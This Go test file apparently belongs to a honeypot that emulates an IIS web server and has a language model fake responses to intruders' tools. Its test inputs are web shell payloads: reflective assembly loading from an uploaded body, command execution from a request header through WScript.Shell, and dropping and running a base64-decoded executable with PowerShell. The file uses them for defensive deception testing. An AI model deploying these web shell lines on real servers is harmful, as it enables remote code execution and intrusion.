package core

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"slices"
	"strings"
	"sync"
	"testing"

	"labrea/internal/model"
	"labrea/internal/shell"
)

// A unit is marked asked before the call, in one step: a request running at the same time does
// not ask it again, even one that started first and reaches it later. A call that got no reply (an
// HTTP error) is asked once more by a later request, and not after a second such call; one that
// got a reply is not asked again. A Windows script, program or assembly unit may take a longer
// reply than a command.
func TestFallbackAsksOnce(t *testing.T) {
	release, started := make(chan struct{}), make(chan struct{}, 1)
	var mu sync.Mutex
	calls := map[string]int{}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Messages []struct{ Content string } `json:"messages"`
		}
		json.NewDecoder(r.Body).Decode(&body)
		user := body.Messages[len(body.Messages)-1].Content
		mu.Lock()
		calls[user]++
		n := calls[user]
		mu.Unlock()
		switch {
		case user == "slow":
			started <- struct{}{}
			<-release
		case user == "flaky" && n == 1, user == "down":
			http.Error(w, "busy", http.StatusServiceUnavailable)
			return
		}
		w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"{\"stdout\": \"ok\", \"exit\": 0}"}}],"usage":{"total_tokens":10}}`))
	}))
	var once sync.Once
	free := func() { once.Do(func() { close(release) }) }
	t.Cleanup(srv.Close)
	t.Cleanup(free) // runs first: a failed test does not leave the handler waiting
	s := &Server{T: NewTracker(DefaultBudget, nil), Tel: NewTelemetry(io.Discard)}
	var err error
	if s.Model, err = model.New(srv.URL+"/v1", "any-model", "k"); err != nil {
		t.Fatal(err)
	}
	a, _ := s.T.Resolve(nil, "ua:lab|203.0.113.5")
	m := hostModel{
		prompt: func(u string) (string, string, bool) { return "system", u, true },
		parse:  func(u, reply string) (shell.Answer, bool) { return shell.Answer{Stdout: "ok\n"}, true },
	}
	ctx := t.Context()
	first := make(chan bool)
	go func() { first <- s.fallback(ctx, a, "web", []string{"slow", "next"}, m) }()
	<-started
	// The second request skips "slow", which the first is asking, and asks "next" first.
	if !s.fallback(ctx, a, "web", []string{"slow", "next"}, m) {
		t.Error("second request: no answer")
	}
	free()
	if !<-first {
		t.Error("first request: no answer")
	}
	for i, want := range []bool{false, true, false} {
		if got := s.fallback(ctx, a, "web", []string{"flaky"}, m); got != want {
			t.Errorf("flaky %d: %v", i, got)
		}
	}
	for range 4 { // a model that never answers the unit: two calls, then no more
		if s.fallback(ctx, a, "web", []string{"down"}, m) {
			t.Error("down: an answer")
		}
	}
	mu.Lock()
	if calls["slow"] != 1 || calls["next"] != 1 || calls["flaky"] != 2 || calls["down"] != 2 {
		t.Errorf("model calls %v", calls)
	}
	mu.Unlock()
	if wm := winModelOf(nil); wm.replyTokens("\x00program: {\"sha256\":\"ab\"}") != 2000 || wm.replyTokens(`program: {"sha256":"ab"}`) != 600 || wm.replyTokens("powershell: x") != 2000 ||
		wm.replyTokens("whoami") != 600 || m.replyTokens("x") != 600 {
		t.Error("reply tokens")
	}
}

// toolModel is a fake model provider for the attacker's tools: an assembly call returns a line
// (an invented address for the member "Bad", which the checks reject), a program prints a line and
// writes C:\Users\Public\system.txt.
type toolModel struct {
	mu      sync.Mutex
	prompts []string
}

func (m *toolModel) calls() int {
	m.mu.Lock()
	defer m.mu.Unlock()
	return len(m.prompts)
}

func (m *toolModel) start(t *testing.T) *httptest.Server {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Messages []struct{ Content string } `json:"messages"`
		}
		json.NewDecoder(r.Body).Decode(&body)
		if len(body.Messages) < 2 {
			t.Errorf("messages: %+v", body.Messages)
			return
		}
		system, user := body.Messages[0].Content, body.Messages[1].Content
		m.mu.Lock()
		m.prompts = append(m.prompts, system+"\n"+user)
		m.mu.Unlock()
		content := `{"stdout": "[+] 3 sessions", "exit": 0}`
		switch {
		case strings.Contains(user, `"member":"Bad"`):
			content = `{"stdout": "connected to 198.51.100.7", "exit": 0}`
		case strings.Contains(system, "one program a session dropped there"):
			content = `{"stdout": "[*] done", "exit": 0, "files": [{"path": "C:\\Users\\Public\\system.txt", "content": "token ok\n"}]}`
		}
		out, _ := json.Marshal(map[string]any{"choices": []any{map[string]any{"message": map[string]any{"role": "assistant", "content": content}}},
			"usage": map[string]any{"total_tokens": 900}})
		w.Write(out)
	}))
	t.Cleanup(srv.Close)
	return srv
}

// The attacker's loader: a late-bound call on what an uploaded assembly made. With a model, the page
// holds the model's text, and the poller's identical request makes no new model call; an answer
// the checks reject gives Nothing, as before, and is not asked again; one request asks at most 3.
func TestModelAssemblyCallThroughNemesIIS(t *testing.T) {
	var fake toolModel
	n := newNemTest(t)
	var err error
	if n.s.Model, err = model.New(fake.start(t).URL+"/v1", "any-model", "k"); err != nil {
		t.Fatal(err)
	}
	asm := nemPE(0x8664, true, "lab-model-asm")
	sum := sha256.Sum256(asm)
	sha := hex.EncodeToString(sum[:])
	store := []string{`HttpRuntime.Cache("ix")=HttpContext.Current.Request.BinaryRead(HttpContext.Current.Request.ContentLength)`, `HttpContext.Current.Response.Write("B_OK")`}
	if r := n.send("POST", "lab-model", asm, false, store, "Content-Type", "application/octet-stream"); r.Code != 200 || r.Body.String() != "B_OK" {
		t.Fatalf("store: %d %q", r.Code, r.Body)
	}
	loader := func(member string) []string {
		return []string{`Dim r=HttpContext.Current.Response`,
			`r.Write(CallByName(CallByName(Reflection.Assembly.Load(HttpRuntime.Cache("ix")),"CreateInstance",1,"R"),"` + member + `",1))`}
	}
	for i := range 2 {
		if r := n.send("GET", "lab-model", nil, false, loader("RunMulti")); r.Code != 200 || r.Body.String() != "[+] 3 sessions" || fake.calls() != 1 {
			t.Fatalf("request %d: %d %q, %d model calls", i, r.Code, r.Body, fake.calls())
		}
	}
	if p := fake.prompts[0]; strings.Contains(p, sha) || strings.Contains(p, "lab-model-asm") || !strings.Contains(p, `Windows PE, machine "x86-64", .NET assembly`) ||
		!strings.Contains(p, `{"type":"R","member":"RunMulti","args":[]}`) {
		t.Errorf("prompt:\n%s", p)
	}
	ev := n.events("model")
	if len(ev) != 1 {
		t.Fatalf("model events: %v", ev)
	}
	if unit, _ := ev[0]["unit"].(string); ev[0]["accepted"] != true || !strings.HasPrefix(unit, "\x00assembly: ") {
		t.Fatalf("model event: %v", ev[0])
	}
	for i := range 2 {
		if r := n.send("GET", "lab-model", nil, false, loader("Bad")); r.Code != 200 || r.Body.String() != "" || fake.calls() != 2 {
			t.Fatalf("rejected %d: %d %q, %d model calls", i, r.Code, r.Body, fake.calls())
		}
	}
	if ev = n.events("model"); len(ev) != 2 || ev[1]["accepted"] != false {
		t.Errorf("model events: %v", ev)
	}
	// Four new calls in one request: three are asked now, the fourth on the next request.
	many := []string{`HttpRuntime.Cache("q")=CallByName(Reflection.Assembly.Load(HttpRuntime.Cache("ix")),"CreateInstance",1,"Q")`, `Dim r=HttpContext.Current.Response`}
	for _, m := range []string{"M1", "M2", "M3", "M4"} {
		many = append(many, `r.Write(CallByName(HttpRuntime.Cache("q"),"`+m+`",1))`)
	}
	if r := n.send("GET", "lab-model", nil, false, many); r.Body.String() != strings.Repeat("[+] 3 sessions", 3) || fake.calls() != 5 {
		t.Errorf("first: %q, %d model calls", r.Body, fake.calls())
	}
	if r := n.send("GET", "lab-model", nil, false, many); r.Body.String() != strings.Repeat("[+] 3 sessions", 4) || fake.calls() != 6 {
		t.Errorf("second: %q, %d model calls", r.Body, fake.calls())
	}
}

// A dropped program started with Start-Process -RedirectStandardOutput: the model's output is in
// the file, and the file the answer writes is in the session, written each time the program runs
// (a del does not lose it). With no model the old answers stay:
// the call gives Nothing, the program prints nothing, and no model event is logged.
func TestModelProgramThroughNemesIIS(t *testing.T) {
	pe := nemPE(0x8664, false, "")
	form := []byte("d=" + url.QueryEscape(base64.StdEncoding.EncodeToString(pe)))
	drop := []string{`System.IO.File.WriteAllBytes("C:\Windows\Tasks\b.exe",Convert.FromBase64String(HttpContext.Current.Request.Form("d")))`, `HttpContext.Current.Response.Write("W_OK")`}
	// The command and the paths come in headers: a backslash in the path is a path separator to IIS.
	run := []string{`Response.Write(CreateObject("WScript.Shell").Exec(HttpContext.Current.Request.Headers("X-C")).StdOut.ReadAll())`}
	cmd := `powershell -c "Start-Process C:\Windows\Tasks\b.exe -ArgumentList 'nopause' -RedirectStandardOutput C:\Windows\Temp\o.txt -Wait; Get-Content C:\Windows\Temp\o.txt"`
	read := []string{`Dim q=HttpContext.Current.Request`, `Response.Write(System.IO.File.ReadAllText(q.Headers("X-A")) & "|" & System.IO.File.ReadAllText(q.Headers("X-B")))`}
	for _, withModel := range []bool{true, false} {
		var fake toolModel
		n := newNemTest(t)
		if withModel {
			var err error
			if n.s.Model, err = model.New(fake.start(t).URL+"/v1", "any-model", "k"); err != nil {
				t.Fatal(err)
			}
		}
		if r := n.send("POST", "lab-prog", form, false, drop, "Content-Type", "application/x-www-form-urlencoded"); r.Code != 200 || r.Body.String() != "W_OK" {
			t.Fatalf("drop: %d %q", r.Code, r.Body)
		}
		r := n.send("GET", "lab-prog", nil, false, run, "X-C", cmd)
		if !withModel {
			if r.Code != 200 || r.Body.String() != "" || len(n.events("model")) != 0 {
				t.Errorf("no model: %d %q %v", r.Code, r.Body, n.events("model"))
			}
			continue
		}
		if r.Code != 200 || r.Body.String() != "[*] done\r\n" || fake.calls() != 1 {
			t.Fatalf("run: %d %q, %d model calls", r.Code, r.Body, fake.calls())
		}
		if r = n.send("GET", "lab-prog", nil, false, read, "X-A", `C:\Windows\Temp\o.txt`, "X-B", `C:\Users\Public\system.txt`); r.Body.String() != "[*] done\r\n|token ok\r\n" {
			t.Errorf("files: %d %q", r.Code, r.Body)
		}
		ev := n.events("model")
		if len(ev) != 1 {
			t.Fatalf("model events: %v", ev)
		}
		unit, _ := ev[0]["unit"].(string)
		files, _ := ev[0]["files"].([]any)
		if ev[0]["accepted"] != true || !strings.HasPrefix(unit, "\x00program: ") || !slices.Equal(files, []any{`C:\Users\Public\system.txt`}) {
			t.Errorf("model event: %v", ev[0])
		}
		if p := fake.prompts[0]; !strings.Contains(p, `"nopause"`) || !strings.Contains(p, `Windows PE, machine "x86-64", native code`) {
			t.Errorf("prompt:\n%s", p)
		}
		// The answer's file is written each time the cached answer is used: deleted, it is back when
		// the program runs again, with no new model call.
		n.send("GET", "lab-prog", nil, false, run, "X-C", `cmd /c del C:\Users\Public\system.txt`)
		if r = n.send("GET", "lab-prog", nil, false, read, "X-A", `C:\Windows\Temp\o.txt`, "X-B", `C:\Users\Public\system.txt`); strings.Contains(r.Body.String(), "token ok") {
			t.Fatalf("not deleted: %d %q", r.Code, r.Body)
		}
		if r = n.send("GET", "lab-prog", nil, false, run, "X-C", cmd); r.Body.String() != "[*] done\r\n" || fake.calls() != 1 {
			t.Fatalf("rerun: %d %q, %d model calls", r.Code, r.Body, fake.calls())
		}
		if r = n.send("GET", "lab-prog", nil, false, read, "X-A", `C:\Windows\Temp\o.txt`, "X-B", `C:\Users\Public\system.txt`); r.Body.String() != "[*] done\r\n|token ok\r\n" {
			t.Errorf("file not back: %d %q", r.Code, r.Body)
		}
		// A new unit's file appears when the program runs, not before it in the same command line.
		n.send("GET", "lab-prog", nil, false, run, "X-C", `cmd /c del C:\Users\Public\system.txt`)
		if r = n.send("GET", "lab-prog", nil, false, run, "X-C", `cmd /c type C:\Users\Public\system.txt & C:\Windows\Tasks\b.exe -x & type C:\Users\Public\system.txt`); r.Body.String() != "[*] done\r\ntoken ok\r\n" || fake.calls() != 2 {
			t.Errorf("new unit: %d %q, %d model calls", r.Code, r.Body, fake.calls())
		}
	}
}
